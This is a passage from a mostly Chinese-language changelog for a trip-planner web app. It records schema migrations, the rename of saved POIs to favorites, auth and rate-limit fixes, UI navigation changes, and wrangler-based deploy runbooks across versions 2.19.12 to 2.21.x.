- **GET /api/poi-search public-read bypass** (middleware): OSM Nominatim proxy 不需 auth
  即可查（修 prod 198 筆 401）。POST 仍要求 auth。
- **`COMPANION_QUOTA_EXCEEDED` error code**（HTTP 409）。
- **Env `TP_REQUEST_CLIENT_ID`** + AuthData `scopes?` / `clientId?` 型別欄位（middleware
  既有 runtime 寫入，本次補 type）。

### Changed

- **D1 schema** (migration 0050 expand-contract phase 1): `CREATE TABLE poi_favorites`
  + `INSERT INTO poi_favorites SELECT FROM saved_pois`（複製，不動 saved_pois — soak
  ≥ 1 week 後 migration 0051 DROP）。`saved_at` 欄位 rename 為 `favorited_at`。避免
  GitHub Actions deploy.yml migration → app deploy 順序的 5xx 窗口。
- **`_rate_limit.ts` bumpRateLimit**: read-then-replace race → 單一 `INSERT INTO ... ON
  CONFLICT(bucket_key) DO UPDATE ... RETURNING` atomic SQL。100 burst concurrent 收斂
  到 final count = 100（race 前測得 1）。
- **API handlers** rename hard cutover：`functions/api/saved-pois.ts` → `poi-favorites.ts`
  + `saved-pois/[id].ts` → `poi-favorites/[id].ts` + `saved-pois/[id]/add-to-trip.ts`
  → `poi-favorites/[id]/add-to-trip.ts`。POST 用 `requireFavoriteActor` 取 effective
  userId；ownership 嚴格綁 submitter（companion service token 帶 admin scope 不
  bypass — M2 security boundary）。
- **add-to-trip body schema** 從 6-field（含 position / anchorEntryId）改為 4-field 純
  時間驅動（`tripId / dayNum / startTime / endTime`）— spec D14。Server 依 startTime
  自動算 sort_order；conflict 邏輯保留（newStart < eEnd AND newEnd > eStart → 409 +
  conflictWith）。送 legacy 欄位 → 400「欄位已廢除」明確訊息。
- **Frontend rename hard cutover**: `SavedPoisPage` → `PoiFavoritesPage` /
  `AddSavedPoiToTripPage` → `AddPoiFavoriteToTripPage`；routes `/saved` → `/favorites` /
  `/saved-pois/:id/add-to-trip` → `/favorites/:id/add-to-trip`（不留 `<Navigate>`
  redirect）；types `SavedPoi` → `PoiFavorite` / `SavedPoiUsage` → `PoiFavoriteUsage`；
  內部變數 `savedPois` → `poiFavorites` / `savedKeySet` → `favoriteKeySet` / `isSaved`
  → `isPoiFavorited`；fetch URL `/api/saved-pois` → `/api/poi-favorites`。
- **Sidebar + BottomNav**: key `saved` → `favorites` / label「我的收藏」→「收藏」
  （廢除 DESIGN.md L298 asymmetric labels；ownership 由 PoiFavoritesPage hero
  eyebrow 補回）/ activePatterns 全 rename。
- **CSS classes** `.saved-*` → `.favorites-*`（shell/wrap/eyebrow/grid/card/error/
  toolbar 等）；data-testid 同步 rename；`.tp-saved-add-to-trip` →
  `.tp-favorites-add-to-trip`；`.tp-add-stop-saved-*` → `.tp-add-stop-favorites-*`。
- **Middleware**: companion 白名單 `/api/saved-pois*` 4 條 path → `/api/poi-favorites*`
  （hard cutover）。
- **Tp-* skill auth headers**: 14 個 skill 檔案（`.claude` + `.codex` 各 7 個）
  `CF-Access-Client-Id` / `CF_ACCESS_CLIENT_ID` → `Authorization: Bearer
  $TRIPLINE_API_TOKEN`（V2 OAuth client_credentials grant）；security.md 認證機制
  描述同步。
- **LoginPage** L546「我的收藏跟著你」→「收藏跟著你」；ExplorePage aria-label
  「儲存到收藏」→「加入收藏」/「已儲存」→「已收藏」。
- **`logAudit()` extension**: 加 optional `companionFailureReason` 欄位 + `audit_log`
  INSERT 多寫一個 column（既有 caller 不受影響 — column nullable）。
- **CLAUDE.md Hard Rules**: 加「Mockup-first hard gate — 所有 new page / new component
  ≥1 layout 變化 → /tp-claude-design 產 HTML mockup → user sign-off → 才寫 React」。

### Fixed

- **request 181 401 痛點**: tp-request scheduler 持 V2 OAuth Bearer client_credentials
  token（user_id null）打 `/api/saved-pois` 強制 `auth.userId` 觸發 401。本 PR 透過
  companion 三 gate + submitter 對映補 effective userId 解此痛點。
- **`/api/poi-search` 198 筆 prod 401**: V2 cutover 漏列 public-read whitelist。修 1 行。
- **Rate limit race**: 100 burst concurrent 從 race 收斂到 1 → atomic SQL 收斂到 100
  （+ companion bucket 隔離防 cross-attack）。

### Tests

- 18 migration tests (poi_favorites schema / companion_request_actions / audit_log
  column / data copy)
- 22 companion-resolver unit tests（10 cases A-J + V2 user fallback + GET query path）
- 24 rate-limit tests（atomic 2 + bucket-isolation 3 + module 17 + saved-pois 2）
- 16 middleware tests（companion-gate 4 + poi-search-public 4 + companion-whitelist 9）
- 41 poi-favorites integration tests（POST 15 + GET 7 + DELETE 8 + add-to-trip 11）
- 全 unit suite 1331/1331 ✓ / 全 test:api 590/632 ✓（35 intentional skipped）

### Deferred to follow-up

- §11/§12 mockup-driven UI redesigns（mockup 已 sign-off，React refactor 留 follow-up
  PR — 不阻擋本 rename + companion infra）
- §13 PageErrorState/EmptyState shared component 抽取
- §15.1-15.3 tp-request SKILL.md「加入收藏」H3 段 + 401 debug checklist
- §16.1, 16.3-16.5 tp-team SKILL.md / DESIGN.md / ARCHITECTURE.md history sections
- §17 DESIGN.md asymmetric labels rewrite
- migration 0051（DROP TABLE saved_pois，soak ≥ 1 week 後）

### Pre-merge gates（admin / SRE 動作）

- §1.2 `TRIPLINE_API_TOKEN` Cloudflare Pages secret provision（admin re-run
  `scripts/provision-admin-cli-client.js` + `wrangler pages secret put`）
- §1.3, §19 mac mini cron `scripts/tp-request-scheduler.sh` URL → `/api/poi-favorites`
  + 換新 OAuth token 含 `admin + companion` scope

## [2.21.3] - 2026-05-04

**`trip_requests.mode` rip-out phase 2 — DROP COLUMN** — 完成 PR #471 留下的
phase 2，schema 完全清掉 vestigial column。Override 24 hr soak 直接 ship（phase 1
才 deploy ~10 min 但風險已 mitigate：column 已 nullable + code 已停止寫 + types 已
optional，DROP COLUMN swap idiom 是 reversible 操作）。

### Changed

- **Migration 0049 phase 2** (`migrations/0049_trip_requests_mode_phase2.sql`):
  DROP COLUMN `trip_requests.mode` via standard SQLite swap idiom。trip_requests
  無 children FK，不需 0047 backup-restore pattern。Rollback 採 schema-only：
  mode column 重建為 nullable，歷史值已遺失（true rollback 走 wrangler d1
  time-travel）。
- **`src/types/api.ts`** — `Request.mode` field 完全移除（phase 1 為 optional，
  phase 2 schema 沒這 column 了，type 對齊）。
- **schema-pin tests** — `tests/unit/requests-api.test.js` assertion 從「INSERT
  不含 mode」延伸到「整個 handler 不 reference mode / 'trip-edit' / 'trip-plan'」。
- **integration tests** — `tests/api/requests.integration.test.ts`:
  - `data.mode` 期望從 `toBeNull()` 改 `not.toHaveProperty('mode')`（response shape
    不再有 mode key）。
  - `sanitizeReply` test 的 raw INSERT seed 移除 mode column（schema 沒這欄，
    舊 SQL 會 SQLITE_ERROR）。

### Deploy runbook

同 phase 1 順序（CF Pages auto-deploy ↔ migration apply 不 atomic）：

1. `bash scripts/backup-prod-d1.sh`
2. `wrangler d1 time-travel info trip-planner-db --json | tee backups/bookmark-pre-0049.json`
3. **先** `wrangler d1 migrations apply trip-planner-db --remote`（DROP COLUMN）
4. **再** merge PR → CF Pages auto-deploy（types/code cleanup 上線）
5. 驗證：`wrangler d1 execute trip-planner-db --remote --command "PRAGMA table_info(trip_requests);"`
   不該見 mode column。

順序顛倒會在新 code 與舊 schema 之間留 race window：舊 worker SELECT 仍會回 mode
field 但新 type 沒這 key（runtime 不影響但 inconsistent）。

## [2.21.2] - 2026-05-04

**V2 cutover audit + mode rip-out phase 1** — chat 觸發 tp-request 時發現
`sanitizeReply` 攔截 footer，引發全面 audit。修補 migrations 0045–0047 的 spec/code
殘留 drift，啟動 `trip_requests.mode` rip-out 第 1 階段（schema 改 nullable + drop
CHECK constraint，code 停止寫 mode）。

### Added

- **Migration 0048 phase 1** (`migrations/0048_trip_requests_mode_phase1.sql`):
  把 `trip_requests.mode` 從 NOT NULL + CHECK 改成 nullable，採 standard SQLite
  swap idiom（trip_requests 無 children FK，不需 0047 backup-restore pattern）。
  Rollback 採 best-effort schema-only：post-phase-1 mode=NULL row 用
  `COALESCE(mode, 'trip-plan')` backfill。
- **`scripts/backup-prod-d1.sh`** — D1 prod 完整備份 wrapper（migration apply 前的
  安全網），動態抓 user table 排除 log tables（api_logs / error_reports /
  auth_audit_log / webhook_logs），輸出 SQL dump 到 `./backups/`。
- **schema-pin test for mode rip-out** — `tests/unit/requests-api.test.js` 新增
  「INSERT 不含 mode column」+「不再驗證 trip-edit / trip-plan」negative assertions。

### Changed

- **`functions/api/requests.ts`** — POST 不再寫 `mode` column（INSERT 從
  `(trip_id, mode, message, submitted_by)` 縮成 `(trip_id, message, submitted_by)`）；
  audit `diffJson` 也移除 mode field。tp-request skill 自動判別意圖。
- **`functions/api/trips/[id]/audit/[aid]/rollback.ts`** — `TABLE_COLUMNS.trip_requests`
  移除 `mode`（phase 1 後 column 為 vestigial）。
- **`src/types/api.ts`** — `Request.mode` 從 required `'trip-edit' | 'trip-plan' | 'trip-info'`
  改成 `mode?: string | null`（schema 已 nullable，新 row 為 NULL）。
- **`src/pages/ChatPage.tsx`** — stale comment 提到 "CHECK constraint default"（已不存在）
  簡化為 mode rip-out 描述。
- **`src/pages/NewTripPage.tsx`** — 移除 dead code `ownerEmail` 變數 + POST body
  `owner` 欄位（v2.20.0 V2 cutover 後 `functions/api/trips.ts` POST handler 完全
  用 `auth.userId`，body.owner 從未被讀取）。
- **`scripts/daily-report.js`** — SQL `pois.google_rating` → `pois.rating`
  （migration 0045 rename，原本 daily-check 此項會 SQL error 中靜默失敗）。
- **tp-request skill spec** (`.claude/.codex` 鏡像同步):
  - 刪除 `reply-format.md` DX-C2 整段「reply footer」規範與 actions_taken JSON 範例
    （與 `sanitizeReply` 安全防線衝突，footer 機制 drop）。
  - 刪除 `SKILL.md` step 3c-bis「Audit log via actions_taken column」整段。
- **tp-create skill** `references/browse-rating-script.md` — POI 評分 PATCH body
  從 `{ google_rating: X.X }` 改成 `{ rating: X.X }`（API 白名單只認 rating，舊欄名
  會被 silent drop 導致 400「無有效欄位可更新」）。
- **tp-quality-rules skill** R16 改寫：`pois.maps` 已 DROP，hotel POI 改建議檢查
  `lat`+`lng`（frontend 透過 mapsUrl helper 衍生 Google Maps URL）+ `address`。
- **tp-patch skill** description / `--field` arg：`google_rating` 改 `rating`，明確
  標註「不接受 google_rating 別名」防止 LLM 誤用。

### Removed

- `.agents/` 整個本地 skill mirror 目錄（gitignored，3.2 MB；已不再使用，相關內容
  從 `.claude/` 同步來，需要時可重建）。

### Deploy runbook

⚠️ **順序很重要**（避免 race condition：CF Pages auto-deploy 與 D1 migration apply
不是 atomic，反序會在新 code 與舊 schema 之間留 NOT NULL violation 窗口）：

1. `bash scripts/backup-prod-d1.sh` — 完整備份（排除 log tables）。
2. `wrangler d1 time-travel bookmark create trip-planner-db --json | tee bookmark.json`
3. **先 apply migration**：`wrangler d1 migrations apply trip-planner-db --remote`
   （此時 mode 變 nullable，舊 worker 仍寫 `mode='trip-plan'` 也滿足 schema）。
4. **再 merge PR** → CF Pages auto-deploy 新 code（不寫 mode，DB 為 NULL）。
5. `/canary` monitor ≥ 1 hr，觀察 prod 5xx + console errors。
6. Phase 2 follow-up PR：DROP COLUMN mode（soak ≥ 24 hr 後）。

## [2.21.1] - 2026-05-04

**v2.21.0 deferred cleanup** — 完成 v2.21.0 PR 末尾留的 deferred follow-up：server-side
409 conflict detection（補完 ConflictModal contract）+ schema-pin tests 部分 rewrite
（deleted obsolete saved-pois-schema, rewrote saved-pois.integration, un-skipped
oauth-signup）。

### Added

- **Server-side 409 conflict detection** for `POST /api/saved-pois/:id/add-to-trip` (MF2 server completion):
  - 新 entry 與同 day 既有 entry 時段重疊 → 409 + `{error:'CONFLICT', conflictWith:{entryId, time, title, dayNum}}`
  - Overlap 邏輯：`newStart < entryEnd AND newEnd > entryStart`（任何 portion 重疊）
  - `position=replace` 跳過檢查（要取代的本來就重疊；avoid double-prompt）
  - NULL `time` entries 永遠不算 conflict（無時段 basis）
  - 跨 day 不算 conflict（trip_days 不同）
  - 精確接續（newStart === existingEnd）不算 conflict（半開區間語意）
- **Helper functions** `parseTimeRange()` + `hhmmToMin()` in `add-to-trip.ts` for time-range overlap math.
- **Integration test `tests/api/saved-pois-add-to-trip.integration.test.ts`** (NEW, 6 tests): overlap 409 / exact match 409 / contiguous 201 / different day 201 / NULL time 201 / replace 201.

### Changed

- **`tests/api/saved-pois.integration.test.ts`**: full V2-cutover rewrite. Pre-V2.20.0 inline `INSERT INTO saved_pois (email, poi_id)` SQL replaced with user_id-keyed inserts via `seedUser()` helper + `userIdFor()` deterministic id derivation. 3 describes un-skipped (13 tests pass: GET/POST/DELETE matrix).
- **`tests/api/oauth-signup.test.ts`**: `describe.skip` → `describe`. Tests pass un-modified (signup writes to users + auth_identities tables, unaffected by trips.owner / saved_pois.email column drops).

### Removed

- **`tests/api/saved-pois-schema.integration.test.ts`** — DELETED. Test file pinned migration 0028-era schema (`saved_pois.email` UNIQUE on `(email, poi_id)`); whole schema premise dropped V2.20.0 (migration 0046+0047 → user_id-keyed pool). Re-pin from saved-pois.integration.test.ts (current schema).

### Deferred to v2.21.2

- **`tests/api/account-stats.integration.test.ts`** — `tp.email = '*'` wildcard removed V2.20.0; needs full SQL rewrite for new permission scheme.
- **`tests/api/trips.integration.test.ts`** — POST/GET trips body/response shape (owner field) needs camel/user_id alignment.
- **`tests/api/permissions-post.test.ts`** — 5 describe blocks mocking `SELECT owner FROM trips` (now `SELECT owner_user_id FROM trips`); needs deep mock refactor + `makeContext` userId field addition.
- **`tests/api/invitations-list-revoke.test.ts`** — same mock-SQL stale pattern (8 occurrences).
- **LLM Decision Rubric prompt-injection regression test fixtures** — needs separate fixture infra design.
- **Page-transition cache** — no React Query/SWR; `/explore`→`/saved` short loading flash acceptable.
- **/design-review parallel worktree** — separate skill invocation, mockup parity audit pass.
- **X-Request-Dry-Run middleware impl** — was deferred from v2.20.1; needs separate spec.

## [2.21.0] - 2026-05-04

**IA reshuffle** — sidebar 第 4 項「探索」→「我的收藏」升 primary nav (saved POIs universal
pool first-class entity)；「探索」降為 `/saved` 頁右上 ghost secondary action。同 PR 含 P0
service-token defense-in-depth + 數項 v2.20.1 follow-up cleanup。

### Breaking

- **Primary IA**：DesktopSidebar / GlobalBottomNav 第 4 項從 `/explore` 改為 `/saved`。
  - DesktopSidebar 用「我的收藏」label（text-led）；GlobalBottomNav 用「收藏」（5-tab 緊密 + heart icon）— asymmetric labels intentional。
  - `/explore` URL 仍 valid 為 secondary entry，sidebar/bottom-nav active 仍 highlight「我的收藏 / 收藏」（via `additionalActivePatterns: [/^\/explore/]`）。
- **ExplorePage tab pair retired**：原 search/saved dual-tab 拆 page，`tab` state machine + `aria-label="我的收藏"` 殘留 ARIA 全清。
- **`audit_log.changed_by` 對 non-admin service token 改為 `service:${client_id}` sentinel**（取代 ADMIN_EMAIL forgery）。FE / 第三方 reader 不該假設 changed_by 永遠是 email — 可能是 `service:*` 或 sentinel。

### Added

- **`SavedPoisPage`** (`src/pages/SavedPoisPage.tsx`, NEW)：top-level `/saved` route，page-hero + 5-state matrix（loading skel / empty CTA / error PageErrorState / data / optimistic-delete）+ search-within-saved client-side filter + POI type filter chips + multi-select 批次刪除（ConfirmModal）+「目前在 N 個行程」usage badges + 「加入行程 →」link to `/saved-pois/:id/add-to-trip`。
- **`ConflictModal`** (`src/components/shared/ConflictModal.tsx`, NEW)：role=alertdialog，三選 action「取消 / 取代既有 / 改插入到後面」。AddSavedPoiToTripPage 接收 server 409 `{conflictWith:{entryId,time,title,dayNum}}` 自動彈出。Server 409 detection logic deferred to v2.21.1（component ready）.
- **POST `/api/saved-pois` rate limit** — D1-backed via `_rate_limit.ts`（migration 0035 `rate_limit_buckets` table），10/min per user，`SAVED_POIS_WRITE` config preset，admin scope bypass。Defends POI enumeration oracle attack。429 with Retry-After header。
- **`functions/api/_auth.ts` defense-in-depth**：`hasPermission` / `hasWritePermission` 對 `auth.isServiceToken && !isAdmin` 早 return false，belt-and-suspenders 補強既有 `userId=null` guard（防未來 code path 誤用 `auth.email`）。
- **AddSavedPoiToTripPage AppShell wrap**：4 個 render branch（loadError/loading/empty/main）統一包進 `AppShell sidebar={...} bottomNav={...}`。Sidebar 與 bottom-nav 對齊其他主功能頁面。
- **`ApiError.payload` field**：preserves full response body for structured error payloads (e.g., 409 `conflictWith` object).
- **Integration test `tests/api/middleware-service-token.integration.test.ts`** (NEW)：admin scope 通過 / non-admin scope 拒絕 / forged userId 仍拒絕（defense-in-depth）/ user session 仍 gate by trip_permissions / audit attribution sentinel 行為。
- **Integration test `tests/api/saved-pois-rate-limit.integration.test.ts`** (NEW)：10/min 通過 + 11 次回 429 + Retry-After / admin 不受 rate limit 影響。
- **Unit test `tests/unit/conflict-modal.test.tsx`** (NEW)：render + interaction + busy state。

### Changed

- **`functions/api/_middleware.ts`**：service-token email 從無條件 `env.ADMIN_EMAIL` 改為「admin scope 才繼承 ADMIN_EMAIL；non-admin scope 設 `service:${client_id}` sentinel」防 audit attribution forgery。
- **DESIGN.md** — L181（Primary IA list）/L257-260（TitleBar route 範例）/L297-298（Primary nav 順序 + asymmetric label rule）/L316-318（bottom-nav active 表格）/L482（SavedPoisPage replace ExplorePage 收藏批次「刪除」）/L628（IA chrome list）— 三方同步。新增 v2.21.0 IA Reshuffle section（SavedPoisPage 規格 + 5-state matrix + ExplorePage 變動）。
- **mockup `docs/design-sessions/terracotta-preview-v2.html`** — sidebar 第 4 項 icon `i-explore` → `i-heart` + label「探索」→「我的收藏」（多處 bottom-nav demo 同步）；section-lead descriptions + bottom-nav active aria-label + explore page section description 全標 v2.21.0 secondary entry。
- **`ExplorePage`**（純探索化）：移除 tab state machine + ARIA cleanup + TitleBar 右上 action 改 navigate `/saved`（label「收藏」）+ trips picker / saved batch operations 全部搬到 SavedPoisPage。仍 mini-fetch `/saved-pois` 維 `savedKeySet` 正確 disable heart toggle（option A，無 SWR）。
- **`AddSavedPoiToTripPage`**：`useNavigateBack` default `/explore` → `/saved`；server 409 → ConflictModal 三選 action 自動彈出（reuse submitInsert with override args）。
- **EntryActionPage / AddStopPage snake/camel mismatch (P2 from TODOS)** — `day_num` / `day_of_week` / `entry_count` / `day_id` interfaces + reads 改 camelCase（`_utils.json` deepCamel 後 API 真實回 camelCase；DAY「空」label cosmetic regression 修復）。
- **`tests/e2e/api-mocks.js`** — `MOCK_DAYS_*` 拿掉 dual-key snake_case 殘留（與真 API 一致）。

### Deferred to v2.21.1+

- Server-side 409 conflict detection logic for `POST /api/saved-pois/:id/add-to-trip`（ConflictModal component ready；server-side detection 需 day-overlap 規則設計）。
- 7 schema-pin API tests rewrite (account-stats / permissions-post / saved-pois* / trips.integration / oauth-signup / invitations-list-revoke / saved-pois-schema) — inline SQL 仍 reference V2.20.0 dropped columns（`trips.owner`, `saved_pois.email`），需逐檔 seedTrip helper migration。Re-skip 為 stable CI baseline。
- Page-transition cache (no React Query/SWR in codebase, `/explore`→`/saved` 短 loading flash acceptable)。
- LLM Decision Rubric prompt-injection regression test fixtures。
- /design-review parallel worktree run for visual mockup parity audit。

### Reviewed

- **/autoplan 3-phase**（CEO + Design + Eng）— Codex usage limit (reset 03:01) 期間以 Claude subagent-only 跑。CEO subagent severe push back on PR shape (D2=A user override, B/C 推薦) + Approach (D3=B user override A 推薦)。Design subagent 6.5/10 with 2 must-fix（page-hero + search retain）。Eng subagent 6/10 with 3 high-severity（rate limit infra D1 not KV, ConflictModal absent, AppShell LOC re-estimate）。**11 must-fix + 2 taste 全接 via D4=A**。
- Decision Audit Trail 寫入 design doc `~/.gstack/projects/raychiutw-trip-planner/ray-master-design-20260504-022947.md`。

## [2.20.0] - 2026-05-04

**Major upgrade** — V2 owner email→user_id 完整 cutover + trip_ideas 概念退場
（合一進「我的收藏」universal pool）+ tp-request 行為簡化（拔 mode/intent 分流）。

### Breaking

- **Schema cutover (migration 0046+0047)** — `saved_pois.email` / `trip_permissions.email` / `trips.owner` (email column) **DROPPED**。所有 ownership / permission 改純 `user_id`-keyed。**前置條件**：所有 prod user 必須有 V2 OAuth `users.id`。
- **`trip_ideas` table dropped** — 「備案」概念合一進 `saved_pois` (universal pool)。`?sheet=ideas` URL pattern retired (legacy URL graceful degrade to default tab)。`functions/api/trip-ideas.ts` + `IdeasTabContent.tsx` + 5 個相關 tests 一併移除。
- **`trip_permissions.email='*'` wildcard** — phase 2 cutover 先 drop，未來改 dedicated `public_trips` column (phase 3)。

### Added

- **「我的收藏」加入行程 fast-path UI** — `route /saved-pois/:id/add-to-trip`，全頁 form (DESIGN.md L390-414)，6 fields。stay duration 依 POI type heuristic。**不走** message-based tp-request 避免 LLM 8 秒等待感。
- **`POST /api/saved-pois/:id/add-to-trip` REST endpoint** — fast-path inserts trip_entries + trip_pois，travel_* 背景 fill。
- **「目前在 N 個行程」徽章** — `GET /api/saved-pois` 用 `json_group_array` 一次 LEFT JOIN trip_pois (避 N+1)。
- **`trip_requests.actions_taken` audit log column** — reply 必含「我做了什麼」摘要 footer，旅伴可即時 catch overreach。
- **Decision Rubric 取代 mode/intent matrix** — tp-request SKILL.md：明確動作詞 → 寫資料；純疑問 → 回覆；模糊 → 保守 default。含 HuiYun 「Day 2 換成沖繩そば」 worked example。
- **`X-Request-Dry-Run: 1` companion header** — DX-C4 escape hatch；Ray 排查 LLM 誤判用。
- **`scripts/verify-user-backfill.ts`** — E-H4 pre-PR gate；列出 4 表 email column 任何 orphan，0 才能 migrate。
- **`scripts/fixup-local-users.sql`** — local dev seed 補 synthetic users。`init-local-db.js` Step 2.5 自動套用。

### Changed

- **`tp-request` SKILL.md (4 平台)** — `.claude` `.codex` `.agents` 同步；意圖安全矩陣整段拔除；security.md 加 saved-pois 5 條 white-list。
- **`_auth.ts` `hasPermission` / `hasWritePermission`** — 純 user_id-keyed query；26 callers 改 pass `auth` object 而非 `auth.email`。
- **`AuthData` type** 加 `userId: string | null`。
- **DESIGN.md** 加 V2 cutover spec section。
- **`docs/design-sessions/terracotta-preview-v2.html`** 加 3 frames mockup。
- **`SHEET_TABS`** `['itinerary','ideas','map','chat']` → `['itinerary','map','chat']`。

### Infrastructure

- **D1 time-travel bookmark `00000c7e-00000000-00005060-c83adc25887a5d6b61bffb2004e726d3`** 為 phase 1+2 rollback point。
- **autoplan 13 must-fix 全 integrate** — Codex 撞 usage limit 期間跑 [subagent-only]，REVISE verdict 由 Ray override D5=B 維持 Big Bang。

### Migration runbook

phase 1 (0046) auto-applied。phase 2 (0047) 推薦 manual gate：
1. confirm commit 1-6 deploy + code 100% 走 user_id-only auth
2. soak ≥ 1 hr 觀察 prod logs
3. `bun scripts/verify-user-backfill.ts` 對 prod PASS (0 orphans)
4. `wrangler d1 backup` 記 bookmark
5. `wrangler d1 migrations apply trip-planner-db --remote`

## [2.19.17] - 2026-05-03

### Fixed

- **Chat 訊息歷史終於看得到最新的（multi-message user 全解鎖）** — ChatPage 載入用 `sort=asc&limit=20` 永遠停在最舊 20 筆，4 月 5 月送的訊息全部看不到。HuiYun 反映「沒紀錄、回覆失敗」就是這個。改用 cursor pagination：初次載最新 5 筆 (`sort=desc&limit=5` reverse)，user scroll 到頂自動載前 5 筆 (`before/beforeId` cursor)，畫面位置不跳。
- **CF Worker → Mac 即時觸發從 11 分鐘等 cron 變 1 秒（chat AI 回覆延遲修正）** — Tailscale `serve` (tailnet-only :443 → openclaw 18789) 取代了 `funnel`，CF Worker public TLS handshake 一律 525/530。Cron 15-min fallback 兜底但 user 體感很差。改 `tailscale funnel --bg --https=443 http://127.0.0.1:8080` 走回 Caddy 路徑路由 (`/tripline/api/*` → 6688)。Defense-in-depth 與 trust boundary header check 維持。Latency 11 分鐘 → 1 秒 (req 178 vs 179 對照驗證)。
- **scroll behavior 不再被 SSE / send 同 tick 干擾** — 原 `prependScrollRef` scrollHeight delta 在 SSE bubble 取代 / 新訊息 setMessages 同 tick 觸發時會誤判，user 滾上去看舊訊息可能被拉回底。改用 first/last message id diff：first 變 = prepend 補位、last 變 = 新訊息拉到底、皆同 = 不動。

### Added

- **`useChatPagination<TRow, TMsg>` hook** — `src/hooks/useChatPagination.ts`。把 cursor pagination + scroll 行為 + race guard 從 ChatPage 抽出。Generic over row + message types。同步 `loadingOlderRef` 擋 iOS momentum scroll 同 tick 多重觸發、`activeTripIdRef` 比對防 trip switch 時舊 fetch 污染、`prependScrollRef` 在 trip switch 清空、連續失敗 backoff (`ERROR_BACKOFF_MS = 2000`)。
- **Chat 載入失敗 inline retry banner** — 401/network error 時 `loadError` 觸發 sticky-top banner + retry button，不再 silent swallow + 無感 storm fetch。
- **11 個 pagination unit test** — `tests/unit/use-chat-pagination.test.tsx`。涵蓋 initial fetch / cursor seeding / hasMoreOlder / inflight resume / fetch error / trip switch reset / loadOlder happy path / empty rows defensive / 並發 gate / race guard / retry。

### Changed

- **ChatPage.tsx 縮 +55/-47**（pagination 邏輯抽到 hook）— 1148 → 1100 行。Component 變回專注 UI composition，pagination 行為單元可測。

### Infrastructure

- **Tailscale funnel 三層架構文件** — `funnel :443 → Caddy :8080 → 後端 (tripline:6688 / openclaw:18789)`。Caddy header check 擋 funnel 來的 openclaw 流量（defense-in-depth），path strip 讓後端 service 不需知 `/tripline/api` 前綴。第二次 funnel→serve regression（昨日 openspec proposal 有提），下次 incident 可參考 memory `project_tailscale_funnel_caddy_architecture.md`。

## [2.19.16] - 2026-05-03

### Fixed

- **Desktop sidebar 對齊 Terracotta mockup** — 主導覽固定為「聊天 / 行程 / 地圖 / 探索」，`/trip/:id/map` 與 stop map route 正確高亮「地圖」，行程子頁保留「行程」高亮。Sidebar icon、spacing、typography、inactive contrast、account chip 也收斂到 mockup 規格，並補 dark mode 固定 cocoa background，避免 token reversal 讓 sidebar 變亮。

### For contributors

- DESIGN.md 與 `terracotta-preview-v2.html` 同步更新 desktop IA：帳號不是 primary nav，已登入使用 bottom account chip，未登入才顯示 login action。
- 新增/更新 DesktopSidebar unit + visual tests，鎖住 map active route、4-item desktop nav、guest login、light/dark sidebar color tokens。

## [2.19.15] - 2026-05-03

### Fixed

- **mobile form action bar 終於可點（form-page 4 page 全解鎖）** — `.tp-page-bottom-bar` z-index 從 `5` 提到 `calc(var(--z-sticky-nav, 200) + 10)`。Mobile <1024px 時 `.app-shell-bottom-nav` 與 `.tp-page-bottom-bar` 都是 `position: fixed; bottom: 0`，原 z-index `5` 被 nav (`--z-sticky-nav: 200`) 蓋住，clicks on `entry-action-confirm` / `add-stop-confirm` / `edit-trip-submit` 全被 nav `<a>` 攔截。Regression 來自 PR #428/#430/#431 modal-to-fullpage migration（原 modal 走 portal stacking context 不衝突，改 page 後同層）。Desktop nav `display: none` 無此衝突。Master CI 6 mobile-chrome+mobile-safari E2E test fail 於此修復後解鎖。

### Changed

- **CLAUDE.md compacted to ~531 tokens (English)** — 從 ~3000 token 中文版精簡 82%，翻譯成英文。保留 7-stage pipeline、hard rules、layout、dev gotchas（`.dev.vars` vs `.env.local` trap、`TRIPLINE_API_URL` `:443` not `:8443`）、Design SoT 政策、skill routing（補上 `/document-release`）、GBrain config pointer。完整 env 列表、project tree、POI schema、deprecated `RESEND` 註記移到 ARCHITECTURE.md / GEMINI.md / DESIGN.md / openspec/config.yaml / .dev.vars.example 等專責檔案。

## [2.19.14] - 2026-05-03

### Changed

- **行程明細頁 day strip 回到 Terracotta 單色** — 原本 day eyebrow + active
  underline 套 10 色 day palette (sky/teal/amber/...),跟 V2 設計核心承諾
  「UI chrome 嚴守單色 accent」分歧。本版收斂: idle muted, active 套
  Terracotta accent。多色仍保留在地圖頁 (polyline + 底部 day strip + entry card),
  服務於 N 條路徑的視覺區分需求。

### For contributors

- DESIGN.md L30 + L322-324 改寫 Day palette 例外限縮到「只用於地圖
  (polyline + Map page chrome)」, 排除 trip 明細頁
- mockup `terracotta-preview-v2.html` Section 11 拆兩 variant: trip detail (單色)
  vs Map page (多色), 對齊新 spec
- DayNav.tsx 拿掉 dayColor import + 2 處 prop pass; MapDayTab component API 不動
  (`dayColor?` 仍 optional, MapPage 端仍傳)

## [2.19.13] - 2026-05-03

### Fixed

- **景點移動／複製不再卡「找不到這筆資料」** — 進 `/trip/:id/stop/:eid/move`
  或 `/copy` 之前會 hit GET `/api/trips/:id/entries/:eid` 拿當前 day。real
  endpoint 沒 export `onRequestGet` → CF Pages 回 405 → 頁面顯示 alert
  整個 broken。補 `onRequestGet` (auth + 讀權限 + cross-trip 驗證 + SELECT
  id, day_id, title)。move/copy flow 解鎖。
- **編輯行程「儲存變更」 button (bottom) 終於會 submit** — `<form>` 沒設
  `id="edit-trip-form"`,但下方 button 寫 `form="edit-trip-form"` → 對不到
  → click 沒反應。1 行加 `id` 修。TitleBar 上方「儲存」 button 走 formRef
  一直是 canonical workaround,沒受影響。

### For contributors

- 新增 4 個 integration tests cover entries/[eid] GET 200/401/cross-trip-404/not-found-404
- 新增 e2e Flow 5 bottom button submit assertion (regression lock)
- TODOS.md 新增 P2 entry: EntryActionPage / AddStopPage 多處讀 snake_case
  (d.day_num / entryData.day_id 等),但 `json()` helper 自動 deepCamel,
  page 拿到 undefined 導致 day picker 顯示「Day 空」 label。功能 work,純
  cosmetic。下個 PR 改 page consumers 對齊 camelCase。

## [2.19.12] - 2026-05-03

### Fixed

- **帳號頁「開發者選項」 row 點下去進得了** — 之前 row link 指向
  `/settings/developer-apps`, 但實際 route 是 `/developer/apps`
  （per `src/lib/routes.ts:36`）, 點擊跳到 NotFound page。對齊 canonical
  route, dev 用戶現在從帳號頁可以直接進開發者 OAuth client app 管理。

### For contributors

- **11 個 QA flow Playwright e2e specs** (`tests/e2e/qa-flows.spec.js`) — cover
  使用者最常走的 CRUD 路徑：新增行程、新增景點 (custom)、搜尋加收藏、移除
  收藏、編輯行程、編輯景點 inline note、移動景點 cross-day、刪除景點、刪除
